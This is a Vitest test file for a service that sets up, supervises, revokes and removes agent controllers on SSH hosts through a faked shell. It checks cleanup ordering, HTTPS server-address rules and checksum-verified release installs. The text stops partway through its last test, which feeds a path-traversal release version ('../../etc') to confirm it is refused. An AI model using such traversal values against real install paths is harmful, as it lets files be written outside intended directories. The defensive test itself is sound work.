import { readFileSync } from 'node:fs';
import { beforeEach, describe, expect, it } from 'vitest';
import { MovedAgentsHereError } from '@shared/core/agent-migration/agent-migration';
import type { PlacedManagedAgent } from '@shared/core/embedded-controller/embedded-controller';
import type { HostControllerStateEvent } from '@shared/core/host-controllers/host-controllers';
import {
  type ConsoleHostRecord,
  type HostControllerDeps,
  type HostControllerRecord,
  HostControllerService,
  type HostShell,
  type OfferedRelease,
  type EnrolledHere,
  controllerToTakeBack,
  HostAlreadyHeldError,
  STANDARD_START_TIMEOUT_MS,
  CLEANUP_RETRY_DELAYS_MS,
  serverUrlProblem,
  RELEASE_VERSION,
  standardUnitName,
} from './host-controller-service';
import {
  ENROLL_SCRIPT,
  ENROLLED_HERE_SCRIPT,
  INSTALL_RELEASE_SCRIPT,
  INSTALL_SERVICE_SCRIPT,
  PREPARE_SCRIPT,
  PRUNE_PACKAGES_SCRIPT,
  SEALING_KEY_SCRIPT,
  STANDARD_RESTART_SCRIPT,
  STANDARD_STOP_SCRIPT,
  START_SCRIPT,
  STATUS_SCRIPT,
  STOP_SCRIPT,
} from './host-scripts';

const HOST = 'build-box';
const SERVER = 'server-1';
const DATA_DIR = `~/.local/state/switch/agent-controller/console-${SERVER}`;
const WORKSPACE = 'workspace-1';
const HASH = 'a'.repeat(64);

type Host = {
  node: string;
  present: boolean;
  systemd: boolean;
  platform: string;
  npm: boolean;
  installRelease: { ok: true; cli: string } | { ok: false; reason: string };
  installService: { ok: true; unit: string } | { ok: false; reason: string };
  /** What the standard unit's status says once installed. */
  standardState: 'running' | 'failed';
  enroll:
    | { ok: true; controllerId: string | null; dataDir: string }
    | { ok: false; reason: string };
  failStart: boolean;
  running: boolean;
  unreachable: boolean;
  /** Marked unreachable from before Console started: SSH is refused until the host is checked again. */
  staleUnreachable: boolean;
  sealingKey: { ok: true; publicKey: string | null } | { ok: false; reason: string };
  /** What the host says is enrolled in this Console's folders already. */
  enrolledHere: EnrolledHere[];
  /** Whether a standard install's unit is in place and was started. */
  standardUp: boolean;
};

let host: Host;
let calls: string[];
let options: Record<string, Record<string, unknown>>;
let records: Map<string, HostControllerRecord>;
/** Failed installs still being cleaned up, by host, server and kind, which `get` and `all` leave out. */
let pendingRecords: Map<string, HostControllerRecord>;
/** How Switch's Devices list shows a controller, by id; null when it isn't the user's. */
let listed: Map<string, 'online' | 'offline' | 'unknown' | 'revoked' | null>;
/** Timed retries the service scheduled, fired by hand. */
let timers: { ms: number; task: () => void; cancelled: boolean }[];
let events: HostControllerStateEvent[];
let revokeOutcome: 'revoked' | 'already_gone' | Error;
let moved: string[];
let serverUrl: string | null;
let release: OfferedRelease | null;
let online: boolean;
let devBuild: boolean;
let clock: number;
/** A record of this Console's controller that a standard one hides, until that one goes. */
let shadowed: ConsoleHostRecord | null;

const RELEASE: OfferedRelease = {
  version: '0.33.4-dev.1002.ga99bd0c',
  url: 'https://github.com/example/switch/releases/download/x/switch-agent-controller-0.33.4-dev.1002.ga99bd0c.tgz',
  sha256: 'b'.repeat(64),
};
const BASE = `~/.local/state/switch/agent-controller/server-${SERVER}`;
const PLACED = `/home/ada/.local/state/switch/agent-controller/server-${SERVER}/workspace-controllers/switch.example.com/workspace-${WORKSPACE}`;
const UNIT = standardUnitName(PLACED);
const CLI = `/home/ada/.local/state/switch/agent-controller/server-${SERVER}/package-${RELEASE.version}/lib/node_modules/switch-agent-controller/cli.mjs`;

function fakeShell(): HostShell {
  return {
    script: async (script, args) => {
      const parsed = args[0]?.startsWith('{') ? JSON.parse(args[0]) : {};
      const name =
        script === PREPARE_SCRIPT
          ? 'prepare'
          : script === ENROLL_SCRIPT
            ? 'enroll'
            : script === START_SCRIPT
              ? 'start'
              : script === STATUS_SCRIPT
                ? 'status'
                : script === STOP_SCRIPT
                  ? 'stop'
                  : script === SEALING_KEY_SCRIPT
                    ? 'sealing-key'
                    : script === INSTALL_RELEASE_SCRIPT
                      ? 'install-release'
                      : script === INSTALL_SERVICE_SCRIPT
                        ? 'install-service'
                        : script === STANDARD_RESTART_SCRIPT
                          ? 'standard-restart'
                          : script === STANDARD_STOP_SCRIPT
                            ? 'standard-stop'
                            : script === PRUNE_PACKAGES_SCRIPT
                              ? 'prune'
                              : script === ENROLLED_HERE_SCRIPT
                                ? 'enrolled-here'
                                : script.includes('renameSync')
                                  ? 'rename'
                                  : 'unknown';
      calls.push(name);
      options[name] = parsed;
      switch (name) {
        case 'prepare':
          return JSON.stringify({
            node: host.node,
            execPath: '/usr/bin/node',
            path: '/home/ada/.local/bin:/usr/bin',
            hostname: 'build-box.internal',
            home: '/home/ada',
            directory: '/home/ada/.local/state/switch/sdk-host',
            present: host.present,
            systemd: host.systemd,
            platform: host.platform,
            npm: host.npm,
          });
        case 'install-release':
          return JSON.stringify(host.installRelease);
        case 'install-service':
          host.standardUp = host.installService.ok;
          return JSON.stringify(host.installService);
        case 'standard-restart':
          host.running = true;
          host.standardUp = true;
          return JSON.stringify({ ok: true });
        case 'standard-stop':
          host.running = false;
          host.standardUp = false;
          return JSON.stringify({ removedBase: true });
        case 'prune':
          return JSON.stringify({ pending: false, removed: ['package-0.33.4-dev.990.gaaaaaaa'] });
        case 'enroll':
          return JSON.stringify(host.enroll);
        case 'start':
          if (host.failStart) throw new Error('systemctl failed');
          host.running = true;
          return JSON.stringify({ pid: 4242 });
        case 'status':
          if (parsed.unit === `${UNIT}.service`)
            return JSON.stringify({
              running: host.standardState === 'running',
              state: host.standardState === 'running' ? 'active' : 'failed',
              code: host.standardState === 'running' ? 0 : 2,
              log: host.standardState === 'running' ? '' : 'Unknown option',
            });
          return JSON.stringify({
            running: host.running,
            state: host.running ? 'running' : 'exited',
            code: host.running ? null : 1,
            log: host.running ? '' : 'last words',
          });
        case 'stop':
          host.running = false;
          return JSON.stringify({ turnedOff: 1 });
        case 'sealing-key':
          return JSON.stringify(host.sealingKey);
        case 'enrolled-here':
          return JSON.stringify({ found: host.enrolledHere });
        default:
          return '';
      }
    },
    upload: async (_local, remote) => {
      calls.push(`upload ${remote.replace(/\.[0-9a-f-]+\.tmp$/, '.tmp')}`);
    },
    close: () => {},
  };
}

function deps(): HostControllerDeps {
  return {
    shell: async () => {
      if (host.unreachable || host.staleUnreachable) throw new Error(`${HOST} is unreachable`);
      return fakeShell();
    },
    records: {
      all: async () => [...records.values()],
      get: async (sshHost, serverId) => records.get(`${sshHost}|${serverId}`) ?? null,
      set: async (record) => {
        const key = `${record.sshHost}|${record.serverId}`;
        if (record.cleanup) {
          calls.push('record pending');
          pendingRecords.set(`${key}|${record.kind}`, record);
          if (records.get(key)?.kind === record.kind) {
            records.delete(key);
            if (record.kind === 'standard' && shadowed) records.set(key, shadowed);
            if (record.kind === 'standard') shadowed = null;
          }
          return;
        }
        calls.push('record');
        records.set(key, record);
      },
      delete: async (sshHost, serverId, kind) => {
        calls.push(`forget ${kind}`);
        const key = `${sshHost}|${serverId}`;
        if (pendingRecords.delete(`${key}|${kind}`)) return;
        if (kind === 'console' && shadowed && records.get(key)?.kind === 'standard') {
          shadowed = null;
          return;
        }
        records.delete(key);
        if (kind === 'standard' && shadowed) {
          records.set(key, shadowed);
          shadowed = null;
        }
      },
      leftover: async (sshHost, serverId) =>
        records.get(`${sshHost}|${serverId}`)?.kind === 'standard' ? shadowed : null,
      pending: async (sshHost) =>
        [...pendingRecords.values()].filter(
          (record) => sshHost === undefined || record.sshHost === sshHost
        ),
    },
    management: {
      enrollmentCode: async () => {
        calls.push('code');
        return 'swce_one-time';
      },
      serverApiUrl: async () => serverUrl,
      read: async (_workspaceId, controllerId) => {
        // A controller named in `listed` is as Switch lists it there (null:
        // not the signed-in user's); any other is the user's own.
        const state =
          controllerId !== null && listed.has(controllerId)
            ? listed.get(controllerId)
            : online && (host.running || (host.standardUp && host.standardState === 'running'))
              ? 'online'
              : 'offline';
        return {
          kind: 'ok',
          controller: state ? { state, lastSeenAt: null } : null,
          agents: [],
        };
      },
      controllerRelease: async () => {
        calls.push('release');
        return release;
      },
      revoke: async () => {
        calls.push('revoke');
        if (revokeOutcome instanceof Error) throw revokeOutcome;
        return revokeOutcome;
      },
    },
    bundles: {
      controller: async () => ({ path: '/app/dist-sidecar/agent-controller.mjs', hash: HASH }),
      sharedHost: async () => '/home/ada/.local/state/switch/sdk-host/shared-host-b.mjs',
    },
    movedAgents: async () => moved,
    emit: (event) => events.push(event),
    log: { info: () => {}, warn: () => {}, error: () => {} },
    now: () => clock,
    sleep: async (ms) => void (clock += ms),
    devBuild,
    checkReachable: async () => {
      calls.push('check reachable');
      host.staleUnreachable = false;
      return !host.unreachable;
    },
    schedule: (task, ms) => {
      const timer = { ms, task, cancelled: false };
      timers.push(timer);
      return () => void (timer.cancelled = true);
    },
  };
}

beforeEach(() => {
  host = {
    node: '22.14.0',
    present: false,
    systemd: true,
    enroll: { ok: true, controllerId: 'controller-7', dataDir: DATA_DIR },
    failStart: false,
    running: false,
    unreachable: false,
    staleUnreachable: false,
    enrolledHere: [],
    standardUp: false,
    sealingKey: { ok: true, publicKey: 'a2V5LW9uLXRoZS1ob3N0' },
    platform: 'linux',
    npm: true,
    installRelease: { ok: true, cli: CLI },
    installService: { ok: true, unit: UNIT },
    standardState: 'running',
  };
  calls = [];
  options = {};
  records = new Map();
  pendingRecords = new Map();
  listed = new Map();
  timers = [];
  events = [];
  revokeOutcome = 'revoked';
  moved = [];
  serverUrl = 'https://switch.example.com';
  release = null;
  online = true;
  devBuild = false;
  clock = Date.parse('2026-10-01T00:00:00Z');
  shadowed = null;
});

describe('making an SSH host a machine', () => {
  it('copies the controller, enrolls it with a one-time code and runs it under systemd', async () => {
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(calls).toEqual([
      'release',
      'prepare',
      `upload /home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs.tmp`,
      'rename',
      'enrolled-here',
      'code',
      'enroll',
      'record',
      'start',
    ]);
    expect(options.enroll).toEqual({
      node: '/usr/bin/node',
      bundle: `/home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs`,
      server: 'https://switch.example.com',
      code: 'swce_one-time',
      name: 'build-box.internal',
      dataDir: `~/.local/state/switch/agent-controller/console-${SERVER}`,
    });
    expect(options.start).toMatchObject({
      supervision: 'systemd',
      unit: `switch-agent-controller-${SERVER}.service`,
    });
    const unit = String(options.start!.unitText);
    expect(unit).toContain(`"/home/ada/.local/state/switch/agent-controller/console-${SERVER}"`);
    expect(unit).toContain('--shared-host-bundle');
    expect(unit).toContain('Restart=on-failure');
    expect(unit).toContain('RestartPreventExitStatus=2 3 4 5 6');
    expect(unit).toContain('"PATH=/home/ada/.local/bin:/usr/bin"');
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      controllerId: 'controller-7',
      supervision: 'systemd',
      sharedHost: '/home/ada/.local/state/switch/sdk-host/shared-host-b.mjs',
    });
    expect(events.length).toBeGreaterThan(0);
  });

  it('keeps the folder the controller says it enrolled in', async () => {
    const beside = `/home/ada/.local/state/switch/agent-controller/console-${SERVER}/workspace-controllers/ws-2`;
    host.enroll = { ok: true, controllerId: 'controller-7', dataDir: beside };
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({ dataDir: beside });
    expect(String(options.start!.unitText)).toContain(`"${beside}"`);
  });

  it('runs it detached where systemd cannot outlive the SSH session', async () => {
    host.systemd = false;
    host.present = true;
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(calls).not.toContain('rename');
    expect(options.start).toMatchObject({ supervision: 'detached' });
    expect(options.start!.args).toMatchObject({
      node: '/usr/bin/node',
      dataDir: `~/.local/state/switch/agent-controller/console-${SERVER}`,
    });
    expect((records.get(`${HOST}|${SERVER}`) as ConsoleHostRecord).supervision).toBe('detached');
  });

  it('refuses a host whose Node cannot run the controller, before anything is installed', async () => {
    host.node = '20.18.0';
    await expect(new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(
      /Node 20\.18\.0.*22\.13/
    );
    expect(calls).toEqual(['release', 'prepare']);
  });

  it('refuses a server the controller would not connect to', async () => {
    serverUrl = 'http://10.0.0.5:8100';
    await expect(new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(
      /https/
    );
    expect(calls).toEqual([]);
  });

  it('keeps nothing when enrolling fails', async () => {
    host.enroll = { ok: false, reason: 'enrollment code is invalid or expired' };
    const service = new HostControllerService(deps());
    await expect(service.enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(/expired/);
    expect(records.size).toBe(0);
    expect(calls).not.toContain('revoke');
    const overview = await service.overview(HOST, SERVER, WORKSPACE);
    expect(overview.phase).toMatchObject({ kind: 'error' });
  });

  it('revokes and cleans up a controller that enrolled but could not start', async () => {
    host.failStart = true;
    await expect(new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(
      'systemctl failed'
    );
    // Stopped before the revoke: an online device is never revoked on the host's word.
    expect(calls.slice(-6)).toEqual([
      'start',
      'stop',
      'record pending',
      'revoke',
      'stop',
      'forget console',
    ]);
    expect(options.stop).toMatchObject({ turnOff: true, wipe: true });
    expect(records.size).toBe(0);
    expect(pendingRecords.size).toBe(0);
  });

  it('keeps one that Switch still lists online after the stop, and revokes it once it is offline', async () => {
    host.failStart = true;
    listed.set('controller-7', 'online');
    const service = new HostControllerService(deps());
    await expect(service.enable(HOST, SERVER, WORKSPACE)).rejects.toThrow('systemctl failed');
    expect(calls).not.toContain('revoke');
    expect(records.size).toBe(0);
    expect(pendingRecords.get(`${HOST}|${SERVER}|console`)?.cleanup).toMatchObject({
      revoked: false,
      hostCleaned: true,
    });
    // A new set-up would take its record's place before its device is revoked.
    host.failStart = false;
    await expect(service.enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(
      `A failed setup on ${HOST} is still being cleaned up: its device is online, so Console can’t remove it yet. Console keeps trying; set the host up again once it’s gone.`
    );
    // Its device is listed with the host, which has no controller of its own now.
    expect(await service.cleanupsOn(SERVER)).toMatchObject([
      { kind: 'console', sshHost: HOST, controllerId: 'controller-7' },
    ]);
    expect(await service.recordsOn(SERVER)).toEqual([]);

    listed.set('controller-7', 'offline');
    const waiting = timers.filter((timer) => !timer.cancelled);
    expect(waiting).toHaveLength(1);
    waiting[0]!.cancelled = true;
    waiting[0]!.task();
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(calls).toContain('revoke');
    expect(pendingRecords.size).toBe(0);
  });

  it('refuses a host already set up for the server', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    await expect(service.enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(/already runs/);
  });
});

describe('the host as a machine afterwards', () => {
  it('reports the controller running, and the server’s view of it', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    const overview = await service.overview(HOST, SERVER, WORKSPACE);
    expect(overview).toMatchObject({
      enrollment: { controllerId: 'controller-7', supervision: 'systemd' },
      process: { kind: 'running' },
      remote: { kind: 'ok', controller: { state: 'online' } },
      phase: { kind: 'off' },
    });
  });

  it('says it cannot tell when the host cannot be reached', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    host.unreachable = true;
    expect((await service.overview(HOST, SERVER, WORKSPACE)).process).toEqual({
      kind: 'unknown',
      reason: `${HOST} is unreachable`,
    });
  });

  it('keeps a failed start again on the card only while the controller is not running', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    host.node = '20.11.0';
    host.running = false;
    await expect(service.restart(HOST, SERVER)).rejects.toThrow(/Node 20.11.0/);
    expect((await service.overview(HOST, SERVER, WORKSPACE)).phase).toMatchObject({
      kind: 'error',
      message: expect.stringContaining('Node 20.11.0'),
    });
    host.running = true;
    expect((await service.overview(HOST, SERVER, WORKSPACE)).phase).toEqual({ kind: 'off' });
    host.running = false;
    expect((await service.overview(HOST, SERVER, WORKSPACE)).phase).toEqual({ kind: 'off' });
  });

  it('starts it again without turning its agents off', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    host.present = true;
    await service.restart(HOST, SERVER);
    expect(calls).toEqual(['prepare', 'stop', 'record', 'start']);
    expect(options.stop).toMatchObject({ turnOff: false, wipe: false });
  });
});

describe('a host controller from an older Console', () => {
  it('is outdated until it is started again on this build', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    const record = records.get(`${HOST}|${SERVER}`) as ConsoleHostRecord;
    expect(await service.outdated(record)).toBe(false);
    expect(
      await service.outdated({ ...record, bundle: '/home/ada/sdk-host/agent-controller-old.mjs' })
    ).toBe(true);
  });
});

describe('enrolling a host again that Switch no longer knows', () => {
  it('wipes the old controller on the host, without a revoke, and enrolls it afresh', async () => {
    const base = deps();
    const service = new HostControllerService({
      ...base,
      management: {
        ...base.management,
        read: async () => ({ kind: 'ok', controller: null, agents: [] }),
      },
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    host.enroll = { ok: true, controllerId: 'controller-8', dataDir: DATA_DIR };
    await service.enrollAgain(HOST, SERVER);
    expect(calls.slice(0, 2)).toEqual(['stop', 'forget console']);
    expect(calls).not.toContain('revoke');
    expect(calls).toContain('code');
    expect(records.get(`${HOST}|${SERVER}`)?.controllerId).toBe('controller-8');
  });

  it('enrolls a host whose controller Switch revoked afresh too', async () => {
    const base = deps();
    const service = new HostControllerService({
      ...base,
      management: {
        ...base.management,
        read: async () => ({
          kind: 'ok',
          controller: { state: 'revoked', lastSeenAt: null },
          agents: [],
        }),
      },
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    host.enroll = { ok: true, controllerId: 'controller-9', dataDir: DATA_DIR };
    await service.enrollAgain(HOST, SERVER);
    expect(records.get(`${HOST}|${SERVER}`)?.controllerId).toBe('controller-9');
  });

  it('refuses while Switch still lists the host', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    await expect(service.enrollAgain(HOST, SERVER)).rejects.toThrow(/still lists build/);
    expect(calls).toEqual([]);
  });
});

describe('removing the host as a machine', () => {
  it('revokes the controller first, then stops it and clears it from the host', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    await service.disable(HOST, SERVER, { force: false });
    expect(calls).toEqual(['revoke', 'stop', 'forget console']);
    expect(options.stop).toMatchObject({ turnOff: true, wipe: true });
    expect(records.size).toBe(0);
  });

  it('changes nothing when Switch refuses the revoke', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    revokeOutcome = new Error('Switch is down');
    await expect(service.disable(HOST, SERVER, { force: false })).rejects.toThrow('Switch is down');
    expect(calls).toEqual(['revoke']);
    expect(records.size).toBe(1);
  });

  it('refuses while agents moved from this Console run there', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    moved = ['builder'];
    const refused = service.disable(HOST, SERVER, { force: false });
    await expect(refused).rejects.toBeInstanceOf(MovedAgentsHereError);
    await expect(refused).rejects.toThrow(/builder .*before turning it off/);
    expect(calls).toEqual([]);
    expect((await service.overview(HOST, SERVER, WORKSPACE)).phase).toEqual({ kind: 'off' });
  });

  it('refuses to remove the host, with nothing changed, while agents moved from this Console run there', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    moved = ['builder'];
    const refused = service.forgetHost(HOST);
    await expect(refused).rejects.toBeInstanceOf(MovedAgentsHereError);
    await expect(refused).rejects.toThrow(
      'build-box runs builder as managed agents for this Console, so it cannot be removed yet. Delete those agents first.'
    );
    await expect(refused).rejects.toMatchObject({ agents: ['builder'] });
    expect(calls).toEqual([]);
    expect(records.size).toBe(1);
  });

  it('forgets a host that cannot be reached once its controller is revoked, when the host is removed', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    host.unreachable = true;
    await service.forgetHost(HOST);
    expect(calls).toEqual(['revoke', 'forget console']);
    expect(records.size).toBe(0);
  });

  it('keeps the record of an unreachable host on a plain turn-off, to be cleaned up later', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    host.unreachable = true;
    await expect(service.disable(HOST, SERVER, { force: false })).rejects.toThrow(
      /removed from Switch, but could not be cleaned up/
    );
    expect(records.size).toBe(1);
  });
});

describe('the server address the controller is given', () => {
  it.each([
    ['https://switch.example.com', null],
    ['http://127.0.0.1:8100', null],
    ['http://localhost:8100', null],
    ['http://10.0.0.5:8100', /https/],
    ['not a url', /not a URL/],
  ])('%s', (url, problem) => {
    if (problem === null) expect(serverUrlProblem(url)).toBeNull();
    else expect(serverUrlProblem(url)).toMatch(problem);
  });
});

describe('the key a host seals logins to', () => {
  it('is read on the host, with the bundle and data directory it was enrolled with', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    const record = records.get(`${HOST}|${SERVER}`) as ConsoleHostRecord;

    expect(await service.sealingPublicKey(record)).toEqual({
      kind: 'key',
      publicKey: 'a2V5LW9uLXRoZS1ob3N0',
    });
    expect(options['sealing-key']).toEqual({
      node: record.node,
      bundle: record.bundle,
      dataDir: record.dataDir,
    });
    host.sealingKey = { ok: true, publicKey: null };
    expect(await service.sealingPublicKey(record)).toEqual({ kind: 'none' });
  });

  it('is unknown when the host cannot be asked, saying why', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    const record = records.get(`${HOST}|${SERVER}`)!;

    host.sealingKey = { ok: false, reason: "Unknown command 'sealing-key'." };
    expect(await service.sealingPublicKey(record)).toEqual({
      kind: 'unknown',
      reason: "Unknown command 'sealing-key'.",
    });
    host.unreachable = true;
    expect(await service.sealingPublicKey(record)).toEqual({
      kind: 'unknown',
      reason: `${HOST} is unreachable`,
    });
  });
});

describe('the standard install', () => {
  beforeEach(() => {
    release = RELEASE;
    // `enroll` puts a standard install's controller in a workspace folder inside the base.
    host.enroll = { ok: true, controllerId: 'controller-7', dataDir: PLACED };
  });

  const PACKAGE = `${BASE}/package-${RELEASE.version}`;
  const upload = `upload /home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs.tmp`;

  it('installs the release the server names with this Console’s bundle, records it with its unit as soon as it enrolls, installs the service, and waits until it is online', async () => {
    online = false;
    let reads = 0;
    const service = new HostControllerService({
      ...deps(),
      management: {
        ...deps().management,
        read: async () => ({
          kind: 'ok',
          controller: { state: ++reads >= 2 ? 'online' : 'offline', lastSeenAt: null },
          agents: [],
        }),
      },
    });
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(calls).toEqual([
      'release',
      'prepare',
      upload,
      'rename',
      'enrolled-here',
      'install-release',
      'code',
      'enroll',
      'record',
      'install-service',
      'status',
      'status',
    ]);
    expect(options['install-release']).toEqual({
      node: '/usr/bin/node',
      bootstrap: `/home/ada/.local/state/switch/sdk-host/agent-controller-${HASH}.mjs`,
      prefix: PACKAGE,
      version: RELEASE.version,
      url: RELEASE.url,
      sha256: RELEASE.sha256,
    });
    expect(options.enroll).toMatchObject({ bundle: CLI, dataDir: BASE });
    expect(options['install-service']).toEqual({
      node: '/usr/bin/node',
      cli: CLI,
      dataDir: PLACED,
    });
    expect(records.get(`${HOST}|${SERVER}`)).toEqual({
      kind: 'standard',
      sshHost: HOST,
      serverId: SERVER,
      controllerId: 'controller-7',
      workspaceId: WORKSPACE,
      name: 'build-box.internal',
      base: BASE,
      dataDir: PLACED,
      unit: UNIT,
      node: '/usr/bin/node',
      installedVersion: RELEASE.version,
      enrolledAt: '2026-10-01T00:00:00.000Z',
    });
  });

  it('names the unit as the controller does, from the shared vectors', async () => {
    const { vectors } = JSON.parse(
      readFileSync(
        new URL(
          '../../../../../../packages/agent-controller/src/testing/service-unit-vectors.json',
          import.meta.url
        ),
        'utf8'
      )
    ) as { vectors: { dataDir: string; unit: string }[] };
    for (const vector of vectors) expect(standardUnitName(vector.dataDir)).toBe(vector.unit);
  });

  it.each([
    ['no_release', (): void => void (release = null)],
    ['not_linux', (): void => void (host.platform = 'darwin')],
    ['no_systemd', (): void => void (host.systemd = false)],
    ['no_npm', (): void => void (host.npm = false)],
  ] as const)(
    'falls back to this Console’s controller, keeping the reason %s',
    async (reason, arrange) => {
      arrange();
      await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
      expect(calls).not.toContain('install-release');
      expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({ kind: 'console', reason });
    }
  );

  it('installs this Console’s controller when the person asks for it, without asking for the release', async () => {
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE, {
      useConsoleController: true,
    });
    expect(calls).not.toContain('release');
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({ kind: 'console', reason: 'chosen' });
  });

  it('on a development build, takes not being asked as this Console’s controller, and installs the standard one only when unticked', async () => {
    devBuild = true;
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      reason: 'dev_build',
    });
    // Not asked because the server names no release: that is the reason, not the build.
    records.clear();
    release = null;
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      reason: 'no_release',
    });
    release = RELEASE;
    records.clear();
    calls = [];
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE, {
      useConsoleController: false,
    });
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({ kind: 'standard' });
  });

  it('removes the package and falls back once, as install_failed, when the release cannot be installed or the host is refused', async () => {
    host.installRelease = { ok: false, reason: 'has SHA-256 0000, not the one Switch named' };
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(calls).toEqual([
      'release',
      'prepare',
      upload,
      'rename',
      'enrolled-here',
      'install-release',
      'standard-stop',
      'code',
      'enroll',
      'record',
      'start',
    ]);
    expect(options['standard-stop']).toEqual({
      unit: null,
      dataDir: PACKAGE,
      base: BASE,
      wipe: true,
    });
    expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
      kind: 'console',
      reason: 'install_failed',
    });

    records.clear();
    calls = [];
    host.installRelease = { ok: true, cli: CLI };
    host.enroll = { ok: false, reason: 'The enrollment code is invalid or expired.' };
    await expect(new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE)).rejects.toThrow(
      /could not be enrolled/
    );
    expect(calls.slice(0, 9)).toEqual([
      'release',
      'prepare',
      upload,
      'rename',
      'enrolled-here',
      'install-release',
      'code',
      'enroll',
      'standard-stop',
    ]);
    expect(calls).not.toContain('revoke');
    expect(options['standard-stop']).toEqual({
      unit: null,
      dataDir: PACKAGE,
      base: BASE,
      wipe: true,
    });
  });

  it.each([
    [
      'the service cannot be installed',
      (): void => void (host.installService = { ok: false, reason: 'no systemd user manager' }),
    ],
    [
      'the service comes up under another name',
      (): void =>
        void (host.installService = { ok: true, unit: 'switch-agent-controller-ffffffff' }),
    ],
    ['the service fails', (): void => void (host.standardState = 'failed')],
    ['it never comes online', (): void => void (online = false)],
  ] as const)(
    'revokes it and removes its unit by the name it recorded when %s, then falls back',
    async (_why, arrange) => {
      arrange();
      await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
      const after = calls.slice(calls.indexOf('install-service') + 1);
      expect(after.slice(after.indexOf('revoke'), after.indexOf('revoke') + 3)).toEqual([
        'revoke',
        'standard-stop',
        'forget standard',
      ]);
      expect(options['standard-stop']).toEqual({
        unit: UNIT,
        dataDir: PLACED,
        base: BASE,
        wipe: true,
      });
      expect(records.get(`${HOST}|${SERVER}`)).toMatchObject({
        kind: 'console',
        reason: 'install_failed',
      });
      if (!online)
        expect(clock - Date.parse('2026-10-01T00:00:00Z')).toBeGreaterThanOrEqual(
          STANDARD_START_TIMEOUT_MS
        );
    }
  );

  it('is never outdated, so healing never redeploys it', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    expect(await service.outdated(records.get(`${HOST}|${SERVER}`)!)).toBe(false);
  });

  it('is restarted by its unit, without redeploying', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    await service.restart(HOST, SERVER);
    expect(calls).toEqual(['standard-restart']);
    expect(options['standard-restart']).toEqual({ unit: UNIT });
  });

  it('has its key read through current', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    await service.sealingPublicKey(records.get(`${HOST}|${SERVER}`)!);
    expect(options['sealing-key']).toEqual({
      node: '/usr/bin/node',
      bundle: `${PLACED}/releases/current/lib/node_modules/switch-agent-controller/cli.mjs`,
      dataDir: PLACED,
    });
  });

  it('has its spare packages tidied once, and says it runs the standard controller', async () => {
    const service = new HostControllerService(deps());
    await service.enable(HOST, SERVER, WORKSPACE);
    calls = [];
    await service.overview(HOST, SERVER, WORKSPACE);
    const overview = await service.overview(HOST, SERVER, WORKSPACE);
    expect(calls.filter((call) => call === 'prune')).toEqual(['prune']);
    expect(options.prune).toEqual({ base: BASE });
    expect(overview.runs).toEqual({ kind: 'standard', installedVersion: RELEASE.version });
  });

  it('refuses a release version that is not one before it goes into a path', async () => {
    release = { ...RELEASE, version: '../../etc' };
    await new HostControllerService(deps()).enable(HOST, SERVER, WORKSPACE);
    expect(calls).not.toContain('install-release');
